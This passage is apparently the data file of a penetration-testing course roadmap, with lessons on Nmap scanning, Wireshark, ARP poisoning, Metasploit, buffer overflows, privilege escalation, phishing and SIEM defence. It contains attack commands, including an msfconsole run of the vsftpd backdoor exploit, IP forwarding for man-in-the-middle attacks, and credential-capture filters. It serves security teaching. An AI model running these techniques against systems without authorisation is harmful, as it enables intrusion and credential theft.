            { name: "Google Hacking Database", url: "https://www.exploit-db.com/google-hacking-database", type: "reading", label: "Exploit-DB" }
          ],
          labId: null
        },
        {
          id: "nmap",
          title: "Nmap & Scanning",
          duration: "3 hrs",
          summary: "Learn to discover hosts, open ports, and running services on a network. Nmap is the foundational tool for network reconnaissance.",
          content: `
            <h2>Network Scanning with Nmap</h2>
            <p>Once passive recon is complete, we move to active recon. This involves interacting directly with the target infrastructure. The undisputed king of network scanning is <strong>Nmap (Network Mapper)</strong>.</p>
            
            <h3>1. Ping Sweeps & Host Discovery</h3>
            <p>Before scanning ports, we need to know which IP addresses are actually online. We do this by sending ICMP Echo Requests (pings) or TCP ACK packets.</p>
            <pre><code>$ nmap -sn 192.168.1.0/24
# The -sn flag disables port scanning, doing only host discovery on the subnet.</code></pre>

            <h3>2. Port Scanning Techniques</h3>
            <p>Nmap offers several methods for determining if a port is open, closed, or filtered by a firewall.</p>
            <ul>
                <li><code>-sS</code> (SYN Scan): The default and most popular. It sends a SYN, waits for a SYN-ACK, and immediately sends an RST (reset) to tear down the connection before it's fully established. This is stealthier than a full connect scan.</li>
                <li><code>-sT</code> (TCP Connect Scan): Completes the full 3-way handshake. Loud and easily logged.</li>
                <li><code>-sU</code> (UDP Scan): Slower, but essential for finding services like DNS, SNMP, and TFTP.</li>
            </ul>

            <h3>3. Service and OS Fingerprinting</h3>
            <p>Knowing a port is open isn't enough; you need to know exactly what software (and version) is running on it to find exploits.</p>
            <pre><code>$ nmap -sV -O 192.168.1.10
# -sV grabs service banners (e.g., "Apache 2.4.49")
# -O attempts to guess the Operating System based on TCP/IP stack behavior</code></pre>

            <h3>4. The Nmap Scripting Engine (NSE)</h3>
            <p>Nmap isn't just a scanner; it's an exploitation framework. NSE allows you to run pre-written Lua scripts against targets to automate vulnerability detection.</p>
            <pre><code>$ nmap --script vuln 192.168.1.10
# Runs a battery of checks for known vulnerabilities against open ports</code></pre>
          `,
          keyPoints: [
            "Host discovery (ping sweeps)",
            "TCP SYN vs Connect scans",
            "UDP scanning",
            "Service version and OS detection (-sV, -O)",
            "Nmap Scripting Engine (NSE)"
          ],
          resources: [
            { name: "TryHackMe: Nmap", url: "https://tryhackme.com/room/furthernmap", type: "lab", label: "Free" },
            { name: "Nmap Official Guide", url: "https://nmap.org/book/man.html", type: "reading", label: "Reference" }
          ],
          labId: null
        },
        {
          id: "wireshark",
          title: "Wireshark & Traffic Analysis",
          duration: "3 hrs",
          summary: "Analyze raw network packets to understand protocols, debug issues, and spot malicious activity in transit.",
          content: `
            <h2>Wireshark & Traffic Analysis</h2>
            <p>Wireshark is the world's foremost and widely-used network protocol analyzer. It acts as a microscope for network traffic, allowing you to intercept, read, and analyze packets traversing a network interface.</p>
            
            <h3>1. The PCAP Format</h3>
            <p>When Wireshark captures traffic, it saves it in a Packet Capture (PCAP) file. As a security analyst, you will often be handed PCAP files from intrusion detection systems to analyze "what happened" during a breach.</p>

            <h3>2. Promiscuous Mode</h3>
            <p>Normally, a network card drops packets that aren't addressed to its own MAC address. <strong>Promiscuous mode</strong> forces the card to accept ALL traffic it sees on the wire (useful in hubs, or when performing ARP spoofing to become a Man-in-the-Middle).</p>

            <h3>3. Display Filters</h3>
            <p>A busy network generates tens of thousands of packets per second. Mastery of display filters is essential to cut through the noise:</p>
            <ul>
                <li><code>ip.addr == 192.168.1.10</code> - Shows only traffic to/from this IP.</li>
                <li><code>tcp.port == 80 &amp;&amp; http.request.method == "POST"</code> - Finds HTTP POST requests (often containing login credentials).</li>
                <li><code>dns.qry.name contains "target.com"</code> - Finds DNS requests for a specific domain.</li>
            </ul>

            <h3>4. Following TCP Streams</h3>
            <p>A single HTTP request is broken down into dozens of TCP packets. Wireshark's "Follow TCP Stream" feature automatically reassembles the payload into a readable format, allowing you to easily view HTML, extracted files, or plaintext passwords sent over FTP/Telnet.</p>
          `,
          keyPoints: [
            "Capturing packets and interface selection",
            "Display filters vs Capture filters",
            "Following TCP/UDP streams",
            "Extracting plaintext credentials (HTTP, FTP, Telnet)",
            "Identifying malicious traffic patterns"
          ],
          resources: [
            { name: "TryHackMe: Wireshark", url: "https://tryhackme.com/room/wireshark", type: "lab", label: "Free" }
          ],
          labId: null
        },
        {
          id: "mitm",
          title: "ARP Poisoning & MitM",
          duration: "3 hrs",
          summary: "Intercept communications between two parties without their knowledge by manipulating local network routing.",
          content: `
            <h2>ARP Poisoning & Man-in-the-Middle (MitM)</h2>
            <p>A Man-in-the-Middle (MitM) attack allows an attacker to secretly intercept, view, and potentially modify data flowing between two endpoints on a network.</p>
            
            <h3>1. How ARP Works</h3>
            <p>The Address Resolution Protocol (ARP) maps IP addresses to physical MAC addresses on a local network. When a router needs to send data to <code>192.168.1.50</code>, it asks, "Who has 192.168.1.50?" and the machine with that IP replies with its MAC address.</p>

            <h3>2. ARP Spoofing (Poisoning)</h3>
            <p>ARP is a stateless and trusting protocol. It doesn't verify if an ARP reply is legitimate. An attacker can send unsolicited (gratuitous) ARP replies to the router saying, "I am 192.168.1.50," and to the victim saying, "I am the router." Now, all traffic between the victim and the internet flows through the attacker's machine.</p>

            <h3>3. IP Forwarding</h3>
            <p>If you don't forward the traffic you intercept, the victim loses internet access (creating a Denial of Service). In Linux, you must enable IP forwarding before launching the attack:</p>
            <pre><code>echo 1 > /proc/sys/net/ipv4/ip_forward</code></pre>

            <h3>4. Exploitation</h3>
            <p>Once you are in the middle, you can use tools like <em>Ettercap</em> or <em>Bettercap</em> to intercept traffic, strip HTTPS (downgrade to HTTP), and capture plaintext passwords, session cookies, and files.</p>
          `,
          keyPoints: [
            "Address Resolution Protocol (ARP) concepts",
            "Forging ARP replies (ARP Spoofing)",
            "IP Forwarding",
            "Capturing intercepted credentials",
            "Defense: Dynamic ARP Inspection (DAI)"
          ],
          resources: [
            { name: "HackTheBox: Network Attacks", url: "https://academy.hackthebox.com/module/details/87", type: "course", label: "Paid" }
          ],
          labId: null
        }
      ]
    },
    {
      id: "phase-4",
      title: "Exploitation",
      subtitle: "Turn vulnerabilities into access",
      icon: "💥",
      difficulty: "advanced",
      color: "#ff4757",
      available: true,
      topics: [
        {
          id: "metasploit",
          title: "Metasploit Basics",
          duration: "4 hrs",
          summary: "Learn to use the world's most widely used penetration testing framework to execute pre-packaged exploits against targets.",
          content: `
            <h2>The Metasploit Framework</h2>
            <p>Metasploit is the industry-standard penetration testing framework. Written in Ruby, it provides a massive database of pre-packaged exploits, payloads, and post-exploitation modules, allowing you to focus on the attack strategy rather than writing custom exploit code.</p>
            
            <h3>1. MSF Architecture</h3>
            <ul>
                <li><strong>Exploits:</strong> The code that takes advantage of a vulnerability to deliver a payload.</li>
                <li><strong>Payloads:</strong> The code that runs on the target <em>after</em> exploitation (e.g., a reverse shell).</li>
                <li><strong>Auxiliary:</strong> Modules for scanning, fuzzing, and gathering information.</li>
            </ul>

            <h3>2. Basic Workflow</h3>
            <p>The typical process of using <code>msfconsole</code>:</p>
            <pre><code>msf6 > search vsftpd 2.3.4
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 > show options
msf6 > set RHOSTS 192.168.1.10
msf6 > exploit</code></pre>

            <h3>3. Bind vs. Reverse Shells</h3>
            <p><strong>Bind Shell:</strong> The payload opens a port on the target machine, and you connect to it. Often blocked by target firewalls.</p>
            <p><strong>Reverse Shell:</strong> The payload forces the target to connect <em>back</em> to your machine. This easily bypasses most incoming firewalls because the target initiates the connection.</p>

            <h3>4. Meterpreter</h3>
            <p>Meterpreter is Metasploit's advanced, dynamically extensible payload. Instead of a simple bash shell, it runs entirely in memory (leaving no files on disk) and provides powerful commands like <code>hashdump</code>, <code>keyscan_start</code>, and <code>screenshot</code>.</p>
          `,
          keyPoints: [
            "msfconsole navigation and workspace management",
            "Searching for exploits (search, info)",
            "Configuring modules (set RHOSTS, LHOST)",
            "Payload types: Bind vs Reverse shells",
            "Meterpreter post-exploitation basics"
          ],
          resources: [
            { name: "TryHackMe: Metasploit", url: "https://tryhackme.com/room/rpmetasploit", type: "lab", label: "Free" }
          ],
          labId: null
        },
        {
          id: "bof",
          title: "Buffer Overflow Concepts",
          duration: "4 hrs",
          summary: "Understand memory corruption vulnerabilities. Learn how writing too much data to a buffer can let you execute arbitrary code.",
          content: `
            <h2>Buffer Overflows (BoF)</h2>
            <p>A buffer overflow occurs when a program writes more data to a block of memory (buffer) than it was allocated to hold. This is a classic vulnerability primarily found in C/C++ applications where developers do not perform bounds checking on user input.</p>
            
            <h3>1. Memory Layout Basics</h3>
            <p>When a program runs, its memory is divided into sections: Code (Text), Data, Heap, and Stack. Local variables and function call details are stored on the <strong>Stack</strong>, which grows downwards. When a function finishes, the CPU looks at the stack to find the Return Address (EIP/RIP) telling it where to go next.</p>

            <h3>2. The Exploit Mechanics</h3>
            <p>If a buffer on the stack holds 64 bytes, and we write 100 A's into it, the extra A's spill over and overwrite adjacent memory. The goal of a BoF exploit is to overwrite the Return Address (EIP) precisely with the memory address of our own malicious code (shellcode).</p>

            <h3>3. The 5 Phases of a Basic BoF</h3>
            <ol>
                <li><strong>Fuzzing:</strong> Sending increasing amounts of data (e.g., 100 A's, 200 A's) until the application crashes.</li>
                <li><strong>Finding the Offset:</strong> Determining <em>exactly</em> how many bytes it takes before we overwrite the EIP. We use cyclic patterns for this.</li>
                <li><strong>Overwriting EIP:</strong> Confirming control by overwriting EIP with "BBBB" (42424242 in hex).</li>
                <li><strong>Finding Bad Characters:</strong> Identifying hex characters (like <code>\\x00</code> null byte) that break the shellcode when sent over the network.</li>
                <li><strong>Generating Shellcode:</strong> Using <code>msfvenom</code> to create the malicious payload and jumping to it via a <code>JMP ESP</code> instruction.</li>
            </ol>
          `,
          keyPoints: [
            "Memory layout: Stack, Heap, Data, Text",
            "x86 Architecture and Registers (EIP, ESP, EBP)",
            "Fuzzing applications to find crashes",
            "Controlling the Instruction Pointer (EIP)",
            "Generating shellcode with msfvenom"
          ],
          resources: [
            { name: "TryHackMe: Buffer Overflows", url: "https://tryhackme.com/room/bof1", type: "lab", label: "Free" }
          ],
          labId: null
        }
      ]
    },
    {
      id: "phase-5",
      title: "Post Exploitation",
      subtitle: "You're in. Now what?",
      icon: "🎯",
      difficulty: "advanced",
      color: "#ff4757",
      available: true,
      topics: [
        {
          id: "privesc",
          title: "Privilege Escalation",
          duration: "5 hrs",
          summary: "You have a low-level shell. Learn techniques to escalate your privileges to root/SYSTEM.",
          content: `
            <h2>Privilege Escalation (PrivEsc)</h2>
            <p>Gaining initial access (getting a shell) is only half the battle. Often, your initial shell will be an unprivileged user (like <code>www-data</code> from a web server). Privilege escalation involves finding local misconfigurations to become <code>root</code> (Linux) or <code>NT AUTHORITY\\SYSTEM</code> (Windows).</p>
            
            <h3>1. Linux PrivEsc: SUID Binaries</h3>
            <p>SUID (Set Owner User ID) is a special file permission in Linux that allows a user to execute a file with the permissions of the file's owner (usually root). If an attacker finds a misconfigured SUID binary (like <code>find</code> or <code>vim</code>), they can abuse it to spawn a root shell. <em>GTFOBins</em> is the ultimate reference for this.</p>

            <h3>2. Linux PrivEsc: Sudo Misconfigurations</h3>
            <p>Administrators sometimes allow users to run specific commands as root without a password via the <code>/etc/sudoers</code> file. If a user can run <code>sudo awk</code> or <code>sudo less</code>, they can escape the program into a root shell.</p>

            <h3>3. Windows PrivEsc: Unquoted Service Paths</h3>
            <p>In Windows, if a service executable path contains spaces and isn't enclosed in quotes (e.g., <code>C:\\Program Files\\My Service\\service.exe</code>), Windows attempts to execute <code>C:\\Program.exe</code> first. If the attacker has write access to <code>C:\\</code>, they can place a malicious <code>Program.exe</code> there, which will run as SYSTEM when the service starts.</p>

            <h3>4. Automated Enumeration Tools</h3>
            <p>Finding these misconfigurations manually is tedious. Attackers upload enumeration scripts like <strong>LinPEAS</strong> (Linux) or <strong>WinPEAS</strong> (Windows) to the target to automatically scan for hundreds of potential PrivEsc vectors.</p>
          `,
          keyPoints: [
            "Linux PrivEsc: SUID/SGID, sudo misconfigurations (GTFOBins)",
            "Linux PrivEsc: Cron jobs, PATH manipulation",
            "Windows PrivEsc: Unquoted Service Paths, AlwaysInstallElevated",
            "Automated enumeration tools (LinPEAS, WinPEAS)"
          ],
          resources: [
            { name: "TryHackMe: Linux PrivEsc", url: "https://tryhackme.com/room/linprivesc", type: "lab", label: "Free" },
            { name: "GTFOBins", url: "https://gtfobins.github.io/", type: "tool", label: "Reference" }
          ],
          labId: null
        }
      ]
    },
    {
      id: "phase-6",
      title: "Red Team Ops",
      subtitle: "Think like an adversary",
      icon: "🔴",
      difficulty: "advanced",
      color: "#a29bfe",
      available: true,
      topics: [
        {
          id: "social-eng",
          title: "Social Engineering",
          duration: "3 hrs",
          summary: "Humans are often the weakest link. Learn how attackers manipulate people into divulging confidential information.",
          content: `
            <h2>Social Engineering & Phishing</h2>
            <p>No matter how strong a company's firewalls and encryption are, the human element remains the most vulnerable point. Social engineering is the psychological manipulation of people into performing actions or divulging confidential information.</p>
            
            <h3>1. Types of Phishing</h3>
            <ul>
                <li><strong>Phishing:</strong> Spray-and-pray emails sent to thousands of targets, hoping a few will click a malicious link or download an attachment.</li>
                <li><strong>Spear Phishing:</strong> Highly targeted attacks aimed at specific individuals, using tailored pretexting (e.g., impersonating an HR manager asking for a W-2 form).</li>
                <li><strong>Whaling:</strong> Spear phishing aimed at high-value targets like CEOs or CFOs.</li>
                <li><strong>Vishing / Smishing:</strong> Voice phishing over phone calls, or SMS phishing via text messages.</li>
            </ul>

            <h3>2. Pretexting & Baiting</h3>
            <p><strong>Pretexting</strong> involves creating a fabricated scenario to persuade a targeted victim to release information or perform an action (e.g., "I'm calling from IT support, we need to reset your password").</p>
            <p><strong>Baiting</strong> relies on a victim's curiosity or greed. A classic example is dropping an infected USB drive labeled "Executive Salaries Q3" in a company parking lot.</p>

            <h3>3. Tools of the Trade</h3>
            <p>Red teamers use tools like the <strong>Social-Engineer Toolkit (SET)</strong> or <strong>GoPhish</strong> to clone legitimate websites (like a Microsoft 365 login portal), send mass emails, and track who clicks the links and submits credentials.</p>
          `,
          keyPoints: [
            "Phishing, Spear Phishing, and Whaling",
            "Pretexting and impersonation",
            "Baiting (e.g., infected USB drops)",
            "Tailgating in physical assessments",
            "Tools: Social Engineer Toolkit (SET), GoPhish"
          ],
          resources: [
            { name: "TryHackMe: Social Engineering", url: "https://tryhackme.com/room/socialengineeringprinciples", type: "course", label: "Free" }
          ],
          labId: null
        }
      ]
    },
    {
      id: "phase-7",
      title: "Defense & Blue Team",
      subtitle: "Protect what you can break",
      icon: "🛡",
      difficulty: "intermediate",
      color: "#74b9ff",
      available: true,
      topics: [
        {
          id: "siem",
          title: "SIEM & Log Analysis",
          duration: "3 hrs",
          summary: "Learn how defenders aggregate logs, detect anomalies, and respond to incidents.",
          content: `
            <h2>SIEM & Log Analysis</h2>
            <p>A good red teamer knows how to attack; a great red teamer knows how their attacks are caught. Understanding the blue team's perspective—defensive operations—is crucial. This centers around <strong>Security Information and Event Management (SIEM)</strong> systems.</p>
            
            <h3>1. What is a SIEM?</h3>
            <p>A SIEM (like Splunk, ELK Stack, or IBM QRadar) aggregates log data from firewalls, servers, endpoints, and applications into a single centralized dashboard. It allows defenders to search massive amounts of data and set up alerts for suspicious activity.</p>

            <h3>2. Log Sources</h3>
            <p>Defenders rely on specific event logs to catch attackers:</p>
            <ul>
                <li><strong>Windows Event Logs:</strong> Tracking Event ID 4624 (Successful Logon) or 4625 (Failed Logon) to detect brute force attacks.</li>
                <li><strong>Sysmon:</strong> Microsoft's System Monitor tracks process creation (e.g., catching <code>cmd.exe</code> spawning from a Word document).</li>
                <li><strong>Web Server Logs:</strong> Catching SQL injection or directory traversal attempts in Apache/Nginx access logs.</li>
            </ul>

            <h3>3. Detection Engineering</h3>
            <p>Defenders write correlation rules to trigger alerts. For example: "If a user fails to log in 10 times in 1 minute, and then successfully logs in, trigger an Impossible Travel or Brute Force alert." Technologies like <strong>YARA</strong> (for malware matching) and <strong>Sigma</strong> (generic signature format for SIEMs) are heavily used.</p>

            <h3>4. The Incident Response (IR) Lifecycle</h3>
            <p>When an alert fires, the IR process begins: Preparation, Identification, Containment (e.g., isolating the machine from the network), Eradication (removing the threat), Recovery, and Lessons Learned.</p>
          `,
          keyPoints: [
            "Log sources: Sysmon, Windows Event Logs, Syslog",
            "SIEM Platforms: Splunk, ELK Stack, QRadar",
            "Writing correlation rules and Sigma/YARA rules",
            "Incident response lifecycle",
            "Threat hunting fundamentals"
          ],
          resources: [
            { name: "TryHackMe: Intro to SIEM", url: "https://tryhackme.com/room/introtosiem", type: "lab", label: "Free" }
          ],
          labId: null
        }
      ]
    }
  ],
  resources: [
    { name: "TryHackMe", desc: "Best beginner-friendly hacking platform. Browser-based labs.", url: "https://tryhackme.com", icon: "🟢", badge: "Recommended" },
    { name: "HackTheBox", desc: "More advanced CTF-style machines. Great for intermediate+.", url: "https://hackthebox.com", icon: "⬛", badge: "Intermediate" },
    { name: "PortSwigger Web Academy", desc: "The best free resource for web hacking. 100% free labs.", url: "https://portswigger.net/web-security", icon: "🔵", badge: "Free" },
    { name: "OverTheWire", desc: "Classic Linux wargames. Start with Bandit.", url: "https://overthewire.org", icon: "🟡", badge: "Free" },
    { name: "PentesterLab", desc: "Hands-on web exploitation exercises.", url: "https://pentesterlab.com", icon: "🔴", badge: "Freemium" },
    { name: "CryptoHack", desc: "Learn cryptography by breaking challenges.", url: "https://cryptohack.org", icon: "🟣", badge: "Free" },
    { name: "OWASP Top 10", desc: "The official web vulnerability reference.", url: "https://owasp.org/Top10/", icon: "🌐", badge: "Reference" },
    { name: "GTFOBins", desc: "Unix binaries that can be used to bypass security.", url: "https://gtfobins.github.io/", icon: "🔧", badge: "Reference" }
  ]
};
